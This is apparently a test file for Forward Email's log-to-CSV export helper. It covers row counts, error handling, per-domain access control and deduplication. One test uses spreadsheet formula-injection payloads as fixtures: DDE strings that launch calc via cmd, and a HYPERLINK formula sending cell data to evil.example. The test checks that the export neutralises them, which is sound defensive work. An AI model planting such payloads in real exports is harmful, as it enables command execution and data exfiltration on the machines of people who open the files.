/**
 * Copyright (c) Forward Email LLC
 * SPDX-License-Identifier: BUSL-1.1
 */

const { randomUUID } = require('node:crypto');
const process = require('node:process');
const zlib = require('node:zlib');

const test = require('ava');
const mongoose = require('mongoose');

const utils = require('../utils');
const Logs = require('#models/logs');
const getLogsCsv = require('#helpers/get-logs-csv');

test.before(utils.setupMongoose);

const now = new Date();
const query = {
  created_at: { $gte: new Date(now.getTime() - 60_000), $lte: now }
};

//
// (each log has its own `hash`, as one saved through the model does: the
// model's unique index on it may be built before these are inserted)
//
test.before(async () => {
  // the query hints the created_at index
  await Logs.collection.createIndex({ created_at: 1 });
  const docs = [];
  for (let i = 0; i < 5000; i++) {
    const _id = new mongoose.Types.ObjectId();
    docs.push({
      _id,
      id: _id.toString(),
      hash: randomUUID(),
      message: 'delivered',
      bounce_category: 'none',
      meta: { session: { id: `session-${i}`, fingerprint: `fp-${i}` } },
      created_at: now,
      updated_at: now
    });
  }

  await Logs.collection.insertMany(docs);
});

test.after.always(utils.teardownMongoose);

test.serial('returns the CSV gzip-compressed with every row', async (t) => {
  const { count, gzip } = await getLogsCsv(now, query, true);
  t.is(count, 5000);
  const csv = zlib.gunzipSync(gzip).toString();
  const lines = csv.trim().split('\n');
  t.is(lines.length, 5001);
  t.true(lines[0].includes('Log ID'));
});

test.serial(
  'rejects instead of hanging when the file cannot be written',
  async (t) => {
    const tmpdir = process.env.TMPDIR;
    process.env.TMPDIR = '/nonexistent-directory-for-logs-csv';
    t.teardown(() => {
      if (tmpdir === undefined) delete process.env.TMPDIR;
      else process.env.TMPDIR = tmpdir;
    });

    const result = await Promise.race([
      getLogsCsv(now, query, true).then(
        () => 'resolved',
        (err) => err.code
      ),
      new Promise((resolve) => {
        setTimeout(resolve, 30_000, 'timed out').unref();
      })
    ]);

    t.is(result, 'ENOENT');
  }
);

test.serial(
  'neutralizes spreadsheet formulas in values from external senders',
  async (t) => {
    const at = new Date(now.getTime() - 10 * 60_000);
    const _id = new mongoose.Types.ObjectId();
    await Logs.collection.insertOne({
      _id,
      id: _id.toString(),
      hash: randomUUID(),
      message: 'bounced',
      bounce_category: 'other',
      err: {
        response: '@SUM(1+1)*cmd|" /C calc"!A0',
        responseCode: 550
      },
      meta: {
        session: {
          id: 'session-formula',
          headers: {
            Subject: '=HYPERLINK("https://evil.example/?"&A1,"Click")',
            'Message-ID': '+1+cmd|"/C calc"!A0',
            To: '-2+3'
          },
          envelope: {
            mailFrom: { address: 'sender@example.com' },
            rcptTo: [{ address: 'to@example.com' }]
          }
        }
      },
      created_at: at,
      updated_at: at
    });

    const { count, gzip } = await getLogsCsv(
      now,
      { created_at: { $gte: new Date(at.getTime() - 1000), $lte: at } },
      true
    );
    t.is(count, 1);
    const [, row] = zlib.gunzipSync(gzip).toString().trim().split('\n');
    const cells = row.slice(1, -1).split('","');
    // SMTP Response, To, Subject and Message-ID columns
    t.is(cells[7], `'@SUM(1+1)*cmd|"" /C calc""!A0`);
    t.is(cells[11], `'-2+3`);
    t.is(cells[12], `'=HYPERLINK(""https://evil.example/?""&A1,""Click"")`);
    t.is(cells[13], `'+1+cmd|""/C calc""!A0`);
    // ordinary values are left alone
    t.is(cells[14], 'sender@example.com');
    t.is(cells[8], '550');
  }
);

test.serial(
  'reads logs as plain data without the large fields the CSV does not use',
  async (t) => {
    const _id = new mongoose.Types.ObjectId();
    const at = new Date(now.getTime() + 1);
    await Logs.collection.insertOne({
      _id,
      hash: randomUUID(),
      message: 'delivered',
      bounce_category: 'none',
      keywords: Array.from({ length: 1000 }, (_, i) => `keyword-${i}`),
      text_message: 'x'.repeat(10_000),
      meta: {
        level: 'info',
        session: {
          id: 'session-plain',
          headers: { Subject: 'Plain subject', To: 'to@example.com' }
        },
        app: { hostname: 'mx1.example.com' }
      },
      created_at: at,
      updated_at: at
    });

    // what the database is asked for, and every log built as a document
    const commands = [];
    const debug = (collection, method, ...args) => {
      if (collection === Logs.collection.name && method === 'find')
        commands.push(args);
    };

    mongoose.set('debug', debug);
    const { $init } = Logs.prototype;
    let built = 0;
    Logs.prototype.$init = function (...args) {
      built++;
      return $init.apply(this, args);
    };

    t.teardown(() => {
      mongoose.set('debug', false);
      Logs.prototype.$init = $init;
    });

    const { gzip } = await getLogsCsv(
      now,
      { created_at: { $gte: at, $lte: at } },
      true
    );
    const lines = zlib.gunzipSync(gzip).toString().trim().split('\n');
    t.is(lines.length, 2);
    // the row still has the log's id, subject and hostname
    t.true(lines[1].startsWith(`"${_id.toString()}","session-plain",`));
    t.true(lines[1].includes('Plain subject'));
    t.true(lines[1].includes('mx1.example.com'));

    t.is(built, 0);
    t.is(commands.length, 1);
    const projection = JSON.stringify(commands[0]);
    t.true(projection.includes('"keywords":0'));
    t.true(projection.includes('"text_message":0'));
  }
);

test.serial(
  'shows an admin of a root domain the recipients of its inherited subdomains only',
  async (t) => {
    const root = `wild-${randomUUID()}.com`;
    const domain = { id: new mongoose.Types.ObjectId().toString(), name: root };
    const _id = new mongoose.Types.ObjectId();
    const at = new Date(now.getTime() - 20 * 60_000);
    await Logs.collection.insertOne({
      _id,
      id: _id.toString(),
      hash: randomUUID(),
      message: 'delivered',
      bounce_category: 'none',
      domains: [new mongoose.Types.ObjectId(domain.id)],
      inherited_hosts: [`anything.${root}`],
      meta: {
        session: {
          id: 'session-inherited',
          envelope: {
            mailFrom: { address: 'sender@sender.example.net' },
            rcptTo: [
              { address: `hello@anything.${root}` },
              { address: `private@separate.${root}` },
              { address: 'bob@other.example.com' }
            ]
          }
        }
      },
      created_at: at,
      updated_at: at
    });

    const csv = async (group, viewerDomain = domain) => {
      const { gzip } = await getLogsCsv(
        now,
        { created_at: { $gte: at, $lte: at } },
        false,
        [{ ...viewerDomain, group }],
        {}
      );
      return zlib.gunzipSync(gzip).toString();
    };

    const admin = await csv('admin');
    t.true(admin.includes(`hello@anything.${root}`));
    t.false(admin.includes(`private@separate.${root}`));
    t.false(admin.includes('bob@other.example.com'));

    const member = await csv('user');
    t.false(member.includes(`hello@anything.${root}`));

    // (an admin of another account's domain of the same name)
    const sameNamed = await csv('admin', {
      id: new mongoose.Types.ObjectId().toString(),
      name: root
    });
    t.false(sameNamed.includes(`hello@anything.${root}`));
  }
);

test.serial(
  'keeps the recipients of a domain of the same name the viewer did not verify out',
  async (t) => {
    const theirs = `theirs-${randomUUID()}.com`;
    const ours = `ours-${randomUUID()}.com`;
    // the viewer verified their own domain and only added the other's name
    const own = {
      id: new mongoose.Types.ObjectId().toString(),
      name: ours,
      group: 'admin'
    };
    const added = {
      id: new mongoose.Types.ObjectId().toString(),
      name: theirs,
      group: 'admin'
    };
    const verified = new mongoose.Types.ObjectId();
    const _id = new mongoose.Types.ObjectId();
    const at = new Date(now.getTime() - 30 * 60_000);
    await Logs.collection.insertOne({
      _id,
      id: _id.toString(),
      hash: randomUUID(),
      message: 'delivered',
      bounce_category: 'none',
      // (linked by the verification records in DNS, see `parseLog`)
      domains: [new mongoose.Types.ObjectId(own.id), verified],
      meta: {
        session: {
          id: 'session-same-name',
          envelope: {
            mailFrom: { address: 'sender@sender.example.net' },
            rcptTo: [{ address: `me@${ours}` }, { address: `hello@${theirs}` }]
          }
        },
        info: {
          forwardedFor: `hello@${theirs}`,
          accepted: ['destination@private.example.org']
        }
      },
      created_at: at,
      updated_at: at
    });

    const csv = async (domains) => {
      const { count, gzip } = await getLogsCsv(
        now,
        { created_at: { $gte: at, $lte: at } },
        false,
        domains,
        {}
      );
      return { count, text: zlib.gunzipSync(gzip).toString() };
    };

    // (the delivery was for the other domain's alias, so it is not shown)
    const viewer = await csv([added, own]);
    t.is(viewer.count, 0);
    t.false(viewer.text.includes(theirs));
    t.false(viewer.text.includes('destination@private.example.org'));

    // (its admin sees it, with their own recipients only)
    const admin = await csv([{ ...added, id: verified.toString() }]);
    t.is(admin.count, 1);
    t.true(admin.text.includes(`hello@${theirs}`));
    t.false(admin.text.includes(`me@${ours}`));
  }
);

test.serial(
  'keeps the deliveries of one message to several aliases',
  async (t) => {
    const at = new Date(now.getTime() - 40 * 60_000);
    const fingerprint = randomUUID();
    const insert = async (info) => {
      const _id = new mongoose.Types.ObjectId();
      await Logs.collection.insertOne({
        _id,
        id: _id.toString(),
        hash: randomUUID(),
        message: 'delivered',
        bounce_category: 'none',
        meta: { session: { id: 'session-several', fingerprint }, info },
        created_at: at,
        updated_at: at
      });
    };

    const imap = (alias) => ({
      response: `Appended to INBOX of ${alias}`,
      accepted: [alias]
    });
    const forward = (to, forwardedFor) => ({
      response: '250 OK',
      accepted: [to],
      forwardedFor
    });
    const count = async () => {
      const result = await getLogsCsv(
        now,
        { created_at: { $gte: at, $lte: at } },
        true
      );
      return result.count;
    };

    await insert(imap('alice@example.com'));
    await insert(imap('bob@example.com'));
    t.is(await count(), 2);

    // (stored and forwarded for one alias is one delivery)
    await insert(forward('one@example.net', 'Alice@example.com'));
    t.is(await count(), 2);

    // (another destination of that alias, and another alias, are not)
    await insert(forward('two@example.net', 'alice@example.com'));
    await insert(forward('three@example.net', ['carol@example.com']));
    t.is(await count(), 4);
  }
);

test.serial(
  'reads the logs of a domain without those of every other domain',
  async (t) => {
    await Logs.collection.createIndex({ domains: 1, created_at: 1 });
    const domain = new mongoose.Types.ObjectId();
    const _id = new mongoose.Types.ObjectId();
    await Logs.collection.insertOne({
      _id,
      id: _id.toString(),
      hash: randomUUID(),
      message: 'delivered',
      bounce_category: 'none',
      domains: [domain],
      meta: { session: { id: 'session-domain' } },
      created_at: now,
      updated_at: now
    });

    const { db } = Logs;
    await db.db.command({ profile: 2 });
    let count;
    try {
      ({ count } = await getLogsCsv(
        now,
        { $and: [{ domains: { $in: [domain] } }] },
        true
      ));
    } finally {
      await db.db.command({ profile: 0 });
    }

    t.is(count, 1);
    const ops = await db
      .collection('system.profile')
      .find({
        ns: `${db.db.databaseName}.${Logs.collection.collectionName}`,
        op: 'query'
      })
      .toArray();
    t.true(ops.length > 0);
    const examined = ops.reduce((sum, op) => sum + (op.docsExamined || 0), 0);
    t.true(examined < 10, `${examined} logs were read`);
  }
);
